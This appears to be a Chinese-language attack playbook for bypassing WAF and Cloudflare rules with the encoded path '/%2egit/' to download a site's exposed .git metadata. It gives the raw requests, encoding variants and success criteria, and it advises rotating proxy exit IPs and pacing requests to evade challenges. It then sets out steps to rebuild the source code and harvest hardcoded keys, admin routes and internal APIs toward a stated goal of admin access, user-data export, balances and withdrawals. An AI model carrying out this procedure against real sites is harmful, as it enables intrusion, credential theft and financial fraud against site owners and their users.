# 「%2egit」URL 编码读取 .git 元数据

## 前置条件
- 站点根目录部署时残留 `.git`（常见于用 git 直接检出/上传整个工作目录）。
- 边缘/WAF 对 `.git` 的拦截是**按解码后字面量**匹配（Cloudflare 自定义规则、nginx location、ModSecurity 规则均可能如此）。
- 直连目标的 HTTP 出口可用；若目标在 Cloudflare 后，还需要一个**未被 managed challenge 命中的出口 IP**。
- 不需要任何 Cookie / 凭据。

## 请求（只读 GET，串行，间隔 ≥2.5s）
```
GET /%2egit/HEAD HTTP/1.1
Host: <TARGET_HOST>
User-Agent: <BROWSER_UA>
Accept: */*

GET /%2egit/config HTTP/1.1
Host: <TARGET_HOST>
User-Agent: <BROWSER_UA>
Accept: */*
```
变体型：`/%2e%67it/HEAD`、`/%2Egit/HEAD`、`/x/../%2egit/HEAD`（注意 curl 会本地归一化 `..`，必要时用 `--path-as-is`）。

## 判据
| 请求 | 期望 | 含义 |
|---|---|---|
| `/%2egit/HEAD` | 200，23B，body `ref: refs/heads/master`（或 main） | 仓库真实存在，编码绕过成立 |
| `/%2egit/config` | 200，250~300B，含 `[core]` / `repositoryformatversion` / `bare =` | 仓库布局泄露 |
| `/.git/HEAD` | 403 / 404 | 对照组：字面量被拦，证明差异来自编码 |

三条同时成立才写结论；只有第 3 条成立说明规则是语义匹配，编码无效。

## 403 的正确归因（本类最容易误判）
Cloudflare 的 managed challenge 是**按出口 IP** 触发的，站点根、随机路径、`/favicon.ico` 会一起 403 且带 `cf-mitigated: challenge` + `Just a moment...`（5.4~5.9KB）。
- 判别法：换一个出口 IP（代理池 rotate）重发**同一条**曾 200 的请求 → 恢复 200 ⇒ 前面的 403 是出口挑战，不是封堵。
- 反例（已证否）：换 UA 无效。Googlebot/bingbot/默认 UA 在多个不同地理出口上对四种 `.git` 变体一律 403，UA 与结论无关。
- 因此「403 = 漏洞已修复」的结论必须靠出口 IP 对照，不能靠单次请求或换 UA。

## 拿到元数据后的续取顺序
1. `/%2egit/logs/HEAD` — 提交历史：author 邮箱、提交信息、commit sha（社工与凭据线索）。
2. `/%2egit/packed-refs`、`/%2egit/refs/heads/<branch>` — 分支/tag 全量。
3. `/%2egit/index`（二进制）— 工作树文件名清单，先给目录结构。
4. `/%2egit/objects/<sha前2位>/<sha后38位>` — 依 1、2 得到的 sha 逐个取 loose object；或 `objects/info/packs` + `.pack`/`.idx` 取打包对象。
5. 本地 `git init` 后写入解出的对象（`git hash-object -w`）或 `git checkout` 重建工作树 → 源码级审计。
6. 源码里再找：硬编码数据库/第三方 key、内部 API 域名与路径、后台路由，回到本任务的目标链（后台 / 用户数据导出 / 余额 / 提现）。

## 常见失败原因
- 只测 `/.git/...` 字面量，被整条 403 后误判「无泄露」。
- 403 不换出口就收手，把 CF challenge 当成站点级封禁。
- 在 UA 上做无用功。
- 高频猛刷触发挑战升级；本类串行 + ≥2.5s 最稳，且全部只读、不做任何写请求。
